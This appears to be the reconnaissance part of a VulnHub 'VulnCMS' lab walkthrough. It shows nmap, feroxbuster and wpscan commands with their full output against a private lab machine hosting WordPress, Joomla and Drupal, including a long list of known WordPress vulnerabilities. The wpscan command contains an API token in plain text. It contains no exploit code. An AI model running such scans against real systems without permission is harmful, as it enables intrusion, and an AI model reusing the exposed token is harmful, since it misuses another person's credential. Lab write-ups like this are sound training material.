---
date: 2025-05-19T21:57:56+08:00
title : 'VulnHub-VulnCMS'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.31.80 -p 22,80,5000,8081,9001 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-19 10:01 EDT
Host is up (0.00054s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 8c:9f:7e:78:82:ef:76:f6:26:23:c9:52:6d:aa:fe:d0 (RSA)
|   256 2a:e2:f6:d2:52:1c:c1:d0:3d:aa:40:e6:b5:08:1d:45 (ECDSA)
|_  256 fa:c9:eb:58:e3:d2:b7:4a:74:77:fc:69:0e:b6:68:08 (ED25519)
80/tcp   open  http    nginx 1.14.0 (Ubuntu)
|_http-title: W3.CSS Template
|_http-server-header: nginx/1.14.0 (Ubuntu)
5000/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-title: fsociety &#8211; Just another WordPress site
|_http-generator: WordPress 5.7.2
|_http-server-header: nginx/1.14.0 (Ubuntu)
8081/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-generator: Joomla! - Open Source Content Management
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: Home
| http-robots.txt: 15 disallowed entries
| /joomla/administrator/ /administrator/ /bin/ /cache/
| /cli/ /components/ /includes/ /installation/ /language/
|_/layouts/ /libraries/ /logs/ /modules/ /plugins/ /tmp/
9001/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-title: fsociety.web
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-generator: Drupal 7 (http://drupal.org)
MAC Address: 08:00:27:3C:22:7A (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.30 seconds


💠 dingtom@192.168.31.187 ~  [10:05:04]
$ feroxbuster -u 'http://192.168.31.80/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404
200      GET      141l      537w     6057c http://192.168.31.80/
200      GET      141l      537w     6057c http://192.168.31.80/index.html
403      GET        7l       11w      178c http://192.168.31.80/.html
200      GET       23l       86w      815c http://192.168.31.80/about.html
200      GET       27l      453w     3141c http://192.168.31.80/home.html
200      GET        5l        5w       53c http://192.168.31.80/robots.txt
301      GET        7l       13w      194c http://192.168.31.80/vulnerable => http://192.168.31.80/vulnerable/
200      GET      363l     1738w   175303c http://192.168.31.80/vulnerable/image4.jpg
200      GET       48l      279w    25832c http://192.168.31.80/vulnerable/image2.jpg
200      GET      554l     3345w   285695c http://192.168.31.80/vulnerable/image3.jpg
200      GET     5322l    30569w  2465048c http://192.168.31.80/vulnerable/image1.png
200      GET       78l      494w    38063c http://192.168.31.80/vulnerable/image6.gif
200      GET     1302l     7336w   649694c http://192.168.31.80/vulnerable/image5.jpg

$ feroxbuster -u 'http://192.168.31.80:8081/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404

403      GET       13l       83w      580c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        7l       11w      178c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        7l       13w      194c http://192.168.31.80:8081/libraries => http://192.168.31.80:8081/libraries/
301      GET        7l       13w      194c http://192.168.31.80:8081/includes => http://192.168.31.80:8081/includes/
200      GET        1l        2w       31c http://192.168.31.80:8081/includes/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/images => http://192.168.31.80:8081/images/
200      GET      372l     1539w    18090c http://192.168.31.80:8081/index.php
200      GET       27l       56w     2692c http://192.168.31.80:8081/templates/protostar/favicon.ico
200      GET       45l      135w     1340c http://192.168.31.80:8081/templates/protostar/js/template.js
200      GET        1l        1w       21c http://192.168.31.80:8081/media/jui/js/jquery-noconflict.js
200      GET        8l      321w    29156c http://192.168.31.80:8081/media/jui/js/bootstrap.min.js
200      GET        4l       17w      491c http://192.168.31.80:8081/media/system/js/caption.js
200      GET     7479l    16885w   159142c http://192.168.31.80:8081/templates/protostar/css/template.css
200      GET        2l      204w     7199c http://192.168.31.80:8081/media/jui/js/jquery-migrate.min.js
200      GET        4l     1412w    95930c http://192.168.31.80:8081/media/jui/js/jquery.min.js
200      GET        4l       83w     2637c http://192.168.31.80:8081/media/jui/js/html5.js
200      GET      213l      683w     9186c http://192.168.31.80:8081/index.php/10-professional-reviews
200      GET      192l      671w     8936c http://192.168.31.80:8081/index.php/10-professional-reviews/3-e-corp
200      GET      199l      694w     9189c http://192.168.31.80:8081/index.php/9-case-studies/1-elliot-at-stell-mountain
200      GET      213l      682w     9069c http://192.168.31.80:8081/index.php/11-reports
200      GET      276l      997w    12488c http://192.168.31.80:8081/index.php/9-case-studies
200      GET      201l      701w     9203c http://192.168.31.80:8081/index.php/9-case-studies/2-you-know-where-you-are
200      GET        1l        2w       31c http://192.168.31.80:8081/media/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/tmp => http://192.168.31.80:8081/tmp/
200      GET      192l      672w     8866c http://192.168.31.80:8081/index.php/11-reports/4-mr-anderson
200      GET      191l      481w     7235c http://192.168.31.80:8081/index.php/component/users
403      GET       83l      246w     2805c http://192.168.31.80:8081/index.php/component/mailto
200      GET      373l     1543w    18130c http://192.168.31.80:8081/
301      GET        7l       13w      194c http://192.168.31.80:8081/media => http://192.168.31.80:8081/media/
301      GET        7l       13w      194c http://192.168.31.80:8081/templates => http://192.168.31.80:8081/templates/
301      GET        7l       13w      194c http://192.168.31.80:8081/media/media => http://192.168.31.80:8081/media/media/
200      GET        1l        2w       31c http://192.168.31.80:8081/libraries/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/modules => http://192.168.31.80:8081/modules/
200      GET        1l        2w       31c http://192.168.31.80:8081/tmp/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/cli => http://192.168.31.80:8081/cli/
301      GET        7l       13w      194c http://192.168.31.80:8081/layouts => http://192.168.31.80:8081/layouts/
301      GET        7l       13w      194c http://192.168.31.80:8081/administrator => http://192.168.31.80:8081/administrator/
301      GET        7l       13w      194c http://192.168.31.80:8081/libraries/cms => http://192.168.31.80:8081/libraries/cms/
301      GET        7l       13w      194c http://192.168.31.80:8081/cache => http://192.168.31.80:8081/cache/
200      GET        1l        2w       31c http://192.168.31.80:8081/cli/index.html
200      GET        1l        2w       31c http://192.168.31.80:8081/layouts/index.html
200      GET        0l        0w        0c http://192.168.31.80:8081/libraries/cms.php
200      GET        1l        2w       31c http://192.168.31.80:8081/cache/index.html
200      GET        1l        2w       31c http://192.168.31.80:8081/images/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/administrator/templates => http://192.168.31.80:8081/administrator/templates/
301      GET        7l       13w      194c http://192.168.31.80:8081/administrator/modules => http://192.168.31.80:8081/administrator/modules/
301      GET        7l       13w      194c http://192.168.31.80:8081/administrator/help => http://192.168.31.80:8081/administrator/help/
200      GET        1l        2w       31c http://192.168.31.80:8081/modules/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/media/contacts => http://192.168.31.80:8081/media/contacts/
301      GET        7l       13w      194c http://192.168.31.80:8081/media/media/images => http://192.168.31.80:8081/media/media/images/
301      GET        7l       13w      194c http://192.168.31.80:8081/images/banners => http://192.168.31.80:8081/images/banners/
301      GET        7l       13w      194c http://192.168.31.80:8081/bin => http://192.168.31.80:8081/bin/
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins => http://192.168.31.80:8081/plugins/
301      GET        7l       13w      194c http://192.168.31.80:8081/layouts/plugins => http://192.168.31.80:8081/layouts/plugins/
200      GET      125l      383w     5465c http://192.168.31.80:8081/administrator/index.php
301      GET        7l       13w      194c http://192.168.31.80:8081/libraries/cms/search => http://192.168.31.80:8081/libraries/cms/search/
301      GET        7l       13w      194c http://192.168.31.80:8081/libraries/cms/help => http://192.168.31.80:8081/libraries/cms/help/
301      GET        7l       13w      194c http://192.168.31.80:8081/layouts/plugins/user => http://192.168.31.80:8081/layouts/plugins/user/
301      GET        7l       13w      194c http://192.168.31.80:8081/administrator/includes => http://192.168.31.80:8081/administrator/includes/
404      GET        7l       13w      178c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET       13l       85w      580c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/search => http://192.168.31.80:8081/plugins/search/
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/content => http://192.168.31.80:8081/plugins/content/
301      GET        7l       13w      194c http://192.168.31.80:8081/templates/protostar/images => http://192.168.31.80:8081/templates/protostar/images/
200      GET        0l        0w        0c http://192.168.31.80:8081/templates/protostar/
301      GET        7l       13w      194c http://192.168.31.80:8081/templates/protostar/img => http://192.168.31.80:8081/templates/protostar/img/
200      GET        0l        0w        0c http://192.168.31.80:8081/templates/protostar/index.php
301      GET        7l       13w      194c http://192.168.31.80:8081/media/contacts/images => http://192.168.31.80:8081/media/contacts/images/
301      GET        7l       13w      194c http://192.168.31.80:8081/templates/protostar/html => http://192.168.31.80:8081/templates/protostar/html/
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/user => http://192.168.31.80:8081/plugins/user/
200      GET        0l        0w        0c http://192.168.31.80:8081/templates/protostar/html/modules.php
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/content/contact => http://192.168.31.80:8081/plugins/content/contact/
200      GET        1l        2w       31c http://192.168.31.80:8081/bin/index.html
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/captcha => http://192.168.31.80:8081/plugins/captcha/
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/search/categories => http://192.168.31.80:8081/plugins/search/categories/
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/search/content => http://192.168.31.80:8081/plugins/search/content/
200      GET        0l        0w        0c http://192.168.31.80:8081/plugins/search/content/content.php
301      GET        7l       13w      194c http://192.168.31.80:8081/plugins/search/tags => http://192.168.31.80:8081/plugins/search/tags/
...

$ wpscan --url http://192.168.31.80:5000/ -e cb,dbe,u,ap --api-token a5ZYRe6esIidxKMZFUDNvanXw7eH5tUobDr8jjFMmoU --random-user-agent --plugins-detection aggressive
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

         WordPress Security Scanner by the WPScan Team
                         Version 3.8.28
       Sponsored by Automattic - https://automattic.com/
       @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
_______________________________________________________________

[i] It seems like you have not updated the database for some time.
[?] Do you want to update now? [Y]es [N]o, default: [N]Y
[i] Updating the Database ...
[i] Update completed.

[+] URL: http://192.168.31.80:5000/ [192.168.31.80]
[+] Started: Mon May 19 10:14:13 2025

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: nginx/1.14.0 (Ubuntu)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://192.168.31.80:5000/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://192.168.31.80:5000/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://192.168.31.80:5000/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 5.7.2 identified (Insecure, released on 2021-05-12).
 | Found By: Emoji Settings (Passive Detection)
 |  - http://192.168.31.80:5000/, Match: 'wp-includes\/js\/wp-emoji-release.min.js?ver=5.7.2'
 | Confirmed By: Meta Generator (Passive Detection)
 |  - http://192.168.31.80:5000/, Match: 'WordPress 5.7.2'
 |
 | [!] 41 vulnerabilities identified:
 |
 | [!] Title: WordPress 5.4 to 5.8 - Data Exposure via REST API
 |     Fixed in: 5.7.3
 |     References:
 |      - https://wpscan.com/vulnerability/38dd7e87-9a22-48e2-bab1-dc79448ecdfb
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-39200
 |      - https://wordpress.org/news/2021/09/wordpress-5-8-1-security-and-maintenance-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/ca4765c62c65acb732b574a6761bf5fd84595706
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-m9hc-7v5q-x8q5
 |
 | [!] Title: WordPress 5.4 to 5.8 - Authenticated XSS in Block Editor
 |     Fixed in: 5.7.3
 |     References:
 |      - https://wpscan.com/vulnerability/5b754676-20f5-4478-8fd3-6bc383145811
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-39201
 |      - https://wordpress.org/news/2021/09/wordpress-5-8-1-security-and-maintenance-release/
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-wh69-25hr-h94v
 |
 | [!] Title: WordPress 5.4 to 5.8 -  Lodash Library Update
 |     Fixed in: 5.7.3
 |     References:
 |      - https://wpscan.com/vulnerability/5d6789db-e320-494b-81bb-e678674f4199
 |      - https://wordpress.org/news/2021/09/wordpress-5-8-1-security-and-maintenance-release/
 |      - https://github.com/lodash/lodash/wiki/Changelog
 |      - https://github.com/WordPress/wordpress-develop/commit/fb7ecd92acef6c813c1fde6d9d24a21e02340689
 |
 | [!] Title: WordPress < 5.8.2 - Expired DST Root CA X3 Certificate
 |     Fixed in: 5.7.4
 |     References:
 |      - https://wpscan.com/vulnerability/cc23344a-5c91-414a-91e3-c46db614da8d
 |      - https://wordpress.org/news/2021/11/wordpress-5-8-2-security-and-maintenance-release/
 |      - https://core.trac.wordpress.org/ticket/54207
 |
 | [!] Title: WordPress < 5.8.3 - SQL Injection via WP_Query
 |     Fixed in: 5.7.5
 |     References:
 |      - https://wpscan.com/vulnerability/7f768bcf-ed33-4b22-b432-d1e7f95c1317
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-21661
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-6676-cqfm-gw84
 |      - https://hackerone.com/reports/1378209
 |
 | [!] Title: WordPress < 5.8.3 - Author+ Stored XSS via Post Slugs
 |     Fixed in: 5.7.5
 |     References:
 |      - https://wpscan.com/vulnerability/dc6f04c2-7bf2-4a07-92b5-dd197e4d94c8
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-21662
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-699q-3hj9-889w
 |      - https://hackerone.com/reports/425342
 |      - https://blog.sonarsource.com/wordpress-stored-xss-vulnerability
 |
 | [!] Title: WordPress 4.1-5.8.2 - SQL Injection via WP_Meta_Query
 |     Fixed in: 5.7.5
 |     References:
 |      - https://wpscan.com/vulnerability/24462ac4-7959-4575-97aa-a6dcceeae722
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-21664
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-jp3p-gw8h-6x86
 |
 | [!] Title: WordPress < 5.8.3 - Super Admin Object Injection in Multisites
 |     Fixed in: 5.7.5
 |     References:
 |      - https://wpscan.com/vulnerability/008c21ab-3d7e-4d97-b6c3-db9d83f390a7
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-21663
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-jmmq-m8p8-332h
 |      - https://hackerone.com/reports/541469
 |
 | [!] Title: WordPress < 5.9.2 - Prototype Pollution in jQuery
 |     Fixed in: 5.7.6
 |     References:
 |      - https://wpscan.com/vulnerability/1ac912c1-5e29-41ac-8f76-a062de254c09
 |      - https://wordpress.org/news/2022/03/wordpress-5-9-2-security-maintenance-release/
 |
 | [!] Title: WordPress < 5.9.2 / Gutenberg < 12.7.2 - Prototype Pollution via Gutenberg’s wordpress/url package
 |     Fixed in: 5.7.6
 |     References:
 |      - https://wpscan.com/vulnerability/6e61b246-5af1-4a4f-9ca8-a8c87eb2e499
 |      - https://wordpress.org/news/2022/03/wordpress-5-9-2-security-maintenance-release/
 |      - https://github.com/WordPress/gutenberg/pull/39365/files
 |
 | [!] Title: WP < 6.0.2 - Reflected Cross-Site Scripting
 |     Fixed in: 5.7.7
 |     References:
 |      - https://wpscan.com/vulnerability/622893b0-c2c4-4ee7-9fa1-4cecef6e36be
 |      - https://wordpress.org/news/2022/08/wordpress-6-0-2-security-and-maintenance-release/
 |
 | [!] Title: WP < 6.0.2 - Authenticated Stored Cross-Site Scripting
 |     Fixed in: 5.7.7
 |     References:
 |      - https://wpscan.com/vulnerability/3b1573d4-06b4-442b-bad5-872753118ee0
 |      - https://wordpress.org/news/2022/08/wordpress-6-0-2-security-and-maintenance-release/
 |
 | [!] Title: WP < 6.0.2 - SQLi via Link API
 |     Fixed in: 5.7.7
 |     References:
 |      - https://wpscan.com/vulnerability/601b0bf9-fed2-4675-aec7-fed3156a022f
 |      - https://wordpress.org/news/2022/08/wordpress-6-0-2-security-and-maintenance-release/
 |
 | [!] Title: WP < 6.0.3 - Stored XSS via wp-mail.php
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/713bdc8b-ab7c-46d7-9847-305344a579c4
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/abf236fdaf94455e7bc6e30980cf70401003e283
 |
 | [!] Title: WP < 6.0.3 - Open Redirect via wp_nonce_ays
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/926cd097-b36f-4d26-9c51-0dfab11c301b
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/506eee125953deb658307bb3005417cb83f32095
 |
 | [!] Title: WP < 6.0.3 - Email Address Disclosure via wp-mail.php
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/c5675b59-4b1d-4f64-9876-068e05145431
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/5fcdee1b4d72f1150b7b762ef5fb39ab288c8d44
 |
 | [!] Title: WP < 6.0.3 - Reflected XSS via SQLi in Media Library
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/cfd8b50d-16aa-4319-9c2d-b227365c2156
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/8836d4682264e8030067e07f2f953a0f66cb76cc
 |
 | [!] Title: WP < 6.0.3 - CSRF in wp-trackback.php
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/b60a6557-ae78-465c-95bc-a78cf74a6dd0
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/a4f9ca17fae0b7d97ff807a3c234cf219810fae0
 |
 | [!] Title: WP < 6.0.3 - Stored XSS via the Customizer
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/2787684c-aaef-4171-95b4-ee5048c74218
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/2ca28e49fc489a9bb3c9c9c0d8907a033fe056ef
 |
 | [!] Title: WP < 6.0.3 - Stored XSS via Comment Editing
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/02d76d8e-9558-41a5-bdb6-3957dc31563b
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/89c8f7919460c31c0f259453b4ffb63fde9fa955
 |
 | [!] Title: WP < 6.0.3 - Content from Multipart Emails Leaked
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/3f707e05-25f0-4566-88ed-d8d0aff3a872
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/3765886b4903b319764490d4ad5905bc5c310ef8
 |
 | [!] Title: WP < 6.0.3 - SQLi in WP_Date_Query
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/1da03338-557f-4cb6-9a65-3379df4cce47
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/d815d2e8b2a7c2be6694b49276ba3eee5166c21f
 |
 | [!] Title: WP < 6.0.3 - Stored XSS via RSS Widget
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/58d131f5-f376-4679-b604-2b888de71c5b
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/929cf3cb9580636f1ae3fe944b8faf8cca420492
 |
 | [!] Title: WP < 6.0.3 - Data Exposure via REST Terms/Tags Endpoint
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/b27a8711-a0c0-4996-bd6a-01734702913e
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/wordpress-develop/commit/ebaac57a9ac0174485c65de3d32ea56de2330d8e
 |
 | [!] Title: WP < 6.0.3 - Multiple Stored XSS via Gutenberg
 |     Fixed in: 5.7.8
 |     References:
 |      - https://wpscan.com/vulnerability/f513c8f6-2e1c-45ae-8a58-36b6518e2aa9
 |      - https://wordpress.org/news/2022/10/wordpress-6-0-3-security-release/
 |      - https://github.com/WordPress/gutenberg/pull/45045/files
 |
 | [!] Title: WP <= 6.2 - Unauthenticated Blind SSRF via DNS Rebinding
 |     References:
 |      - https://wpscan.com/vulnerability/c8814e6e-78b3-4f63-a1d3-6906a84c1f11
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2022-3590
 |      - https://blog.sonarsource.com/wordpress-core-unauthenticated-blind-ssrf/
 |
 | [!] Title: WP < 6.2.1 - Directory Traversal via Translation Files
 |     Fixed in: 5.7.9
 |     References:
 |      - https://wpscan.com/vulnerability/2999613a-b8c8-4ec0-9164-5dfe63adf6e6
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-2745
 |      - https://wordpress.org/news/2023/05/wordpress-6-2-1-maintenance-security-release/
 |
 | [!] Title: WP < 6.2.1 - Thumbnail Image Update via CSRF
 |     Fixed in: 5.7.9
 |     References:
 |      - https://wpscan.com/vulnerability/a03d744a-9839-4167-a356-3e7da0f1d532
 |      - https://wordpress.org/news/2023/05/wordpress-6-2-1-maintenance-security-release/
 |
 | [!] Title: WP < 6.2.1 - Contributor+ Stored XSS via Open Embed Auto Discovery
 |     Fixed in: 5.7.9
 |     References:
 |      - https://wpscan.com/vulnerability/3b574451-2852-4789-bc19-d5cc39948db5
 |      - https://wordpress.org/news/2023/05/wordpress-6-2-1-maintenance-security-release/
 |
 | [!] Title: WP < 6.2.2 - Shortcode Execution in User Generated Data
 |     Fixed in: 5.7.9
 |     References:
 |      - https://wpscan.com/vulnerability/ef289d46-ea83-4fa5-b003-0352c690fd89
 |      - https://wordpress.org/news/2023/05/wordpress-6-2-1-maintenance-security-release/
 |      - https://wordpress.org/news/2023/05/wordpress-6-2-2-security-release/
 |
 | [!] Title: WP < 6.2.1 - Contributor+ Content Injection
 |     Fixed in: 5.7.9
 |     References:
 |      - https://wpscan.com/vulnerability/1527ebdb-18bc-4f9d-9c20-8d729a628670
 |      - https://wordpress.org/news/2023/05/wordpress-6-2-1-maintenance-security-release/
 |
 | [!] Title: WP 5.6-6.3.1 - Reflected XSS via Application Password Requests
 |     Fixed in: 5.7.10
 |     References:
 |      - https://wpscan.com/vulnerability/da1419cc-d821-42d6-b648-bdb3c70d91f2
 |      - https://wordpress.org/news/2023/10/wordpress-6-3-2-maintenance-and-security-release/
 |
 | [!] Title: WP < 6.3.2 - Denial of Service via Cache Poisoning
 |     Fixed in: 5.7.10
 |     References:
 |      - https://wpscan.com/vulnerability/6d80e09d-34d5-4fda-81cb-e703d0e56e4f
 |      - https://wordpress.org/news/2023/10/wordpress-6-3-2-maintenance-and-security-release/
 |
 | [!] Title: WP < 6.3.2 - Subscriber+ Arbitrary Shortcode Execution
 |     Fixed in: 5.7.10
 |     References:
 |      - https://wpscan.com/vulnerability/3615aea0-90aa-4f9a-9792-078a90af7f59
 |      - https://wordpress.org/news/2023/10/wordpress-6-3-2-maintenance-and-security-release/
 |
 | [!] Title: WP < 6.3.2 - Contributor+ Comment Disclosure
 |     Fixed in: 5.7.10
 |     References:
 |      - https://wpscan.com/vulnerability/d35b2a3d-9b41-4b4f-8e87-1b8ccb370b9f
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-39999
 |      - https://wordpress.org/news/2023/10/wordpress-6-3-2-maintenance-and-security-release/
 |
 | [!] Title: WP < 6.3.2 - Unauthenticated Post Author Email Disclosure
 |     Fixed in: 5.7.10
 |     References:
 |      - https://wpscan.com/vulnerability/19380917-4c27-4095-abf1-eba6f913b441
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-5561
 |      - https://wpscan.com/blog/email-leak-oracle-vulnerability-addressed-in-wordpress-6-3-2/
 |      - https://wordpress.org/news/2023/10/wordpress-6-3-2-maintenance-and-security-release/
 |
 | [!] Title: WordPress < 6.4.3 - Deserialization of Untrusted Data
 |     Fixed in: 5.7.11
 |     References:
 |      - https://wpscan.com/vulnerability/5e9804e5-bbd4-4836-a5f0-b4388cc39225
 |      - https://wordpress.org/news/2024/01/wordpress-6-4-3-maintenance-and-security-release/
 |
 | [!] Title: WordPress < 6.4.3 - Admin+ PHP File Upload
 |     Fixed in: 5.7.11
 |     References:
 |      - https://wpscan.com/vulnerability/a8e12fbe-c70b-4078-9015-cf57a05bdd4a
 |      - https://wordpress.org/news/2024/01/wordpress-6-4-3-maintenance-and-security-release/
 |
 | [!] Title: WordPress < 6.5.5 - Contributor+ Stored XSS in HTML API
 |     Fixed in: 5.7.12
 |     References:
 |      - https://wpscan.com/vulnerability/2c63f136-4c1f-4093-9a8c-5e51f19eae28
 |      - https://wordpress.org/news/2024/06/wordpress-6-5-5/
 |
 | [!] Title: WordPress < 6.5.5 - Contributor+ Stored XSS in Template-Part Block
 |     Fixed in: 5.7.12
 |     References:
 |      - https://wpscan.com/vulnerability/7c448f6d-4531-4757-bff0-be9e3220bbbb
 |      - https://wordpress.org/news/2024/06/wordpress-6-5-5/
 |
 | [!] Title: WordPress < 6.5.5 - Contributor+ Path Traversal in Template-Part Block
 |     Fixed in: 5.7.12
 |     References:
 |      - https://wpscan.com/vulnerability/36232787-754a-4234-83d6-6ded5e80251c
 |      - https://wordpress.org/news/2024/06/wordpress-6-5-5/

[i] The main theme could not be detected.

[+] Enumerating All Plugins (via Aggressive Methods)
 Checking Known Locations - Time: 00:10:01 <========================================================================> (110635 / 110635) 100.00% Time: 00:10:01[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] Plugin(s) Identified:

[+] akismet
 | Location: http://192.168.31.80:5000/wp-content/plugins/akismet/
 | Last Updated: 2025-05-07T16:30:00.000Z
 | Readme: http://192.168.31.80:5000/wp-content/plugins/akismet/readme.txt
 | [!] The version is out of date, the latest version is 5.4
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.31.80:5000/wp-content/plugins/akismet/, status: 200
 |
 | Version: 4.1.9 (100% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.31.80:5000/wp-content/plugins/akismet/readme.txt
 | Confirmed By: Readme - ChangeLog Section (Aggressive Detection)
 |  - http://192.168.31.80:5000/wp-content/plugins/akismet/readme.txt

[+] feed
 | Location: http://192.168.31.80:5000/wp-content/plugins/feed/
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.31.80:5000/wp-content/plugins/feed/, status: 200
 |
 | The version could not be determined.

[+] Enumerating Config Backups (via Passive and Aggressive Methods)
 Checking Config Backups - Time: 00:00:00 <===============================================================================> (137 / 137) 100.00% Time: 00:00:00
[i] No Config Backups Found.

[+] Enumerating DB Exports (via Passive and Aggressive Methods)
 Checking DB Exports - Time: 00:00:00 <=====================================================================================> (75 / 75) 100.00% Time: 00:00:00
[i] No DB Exports Found.

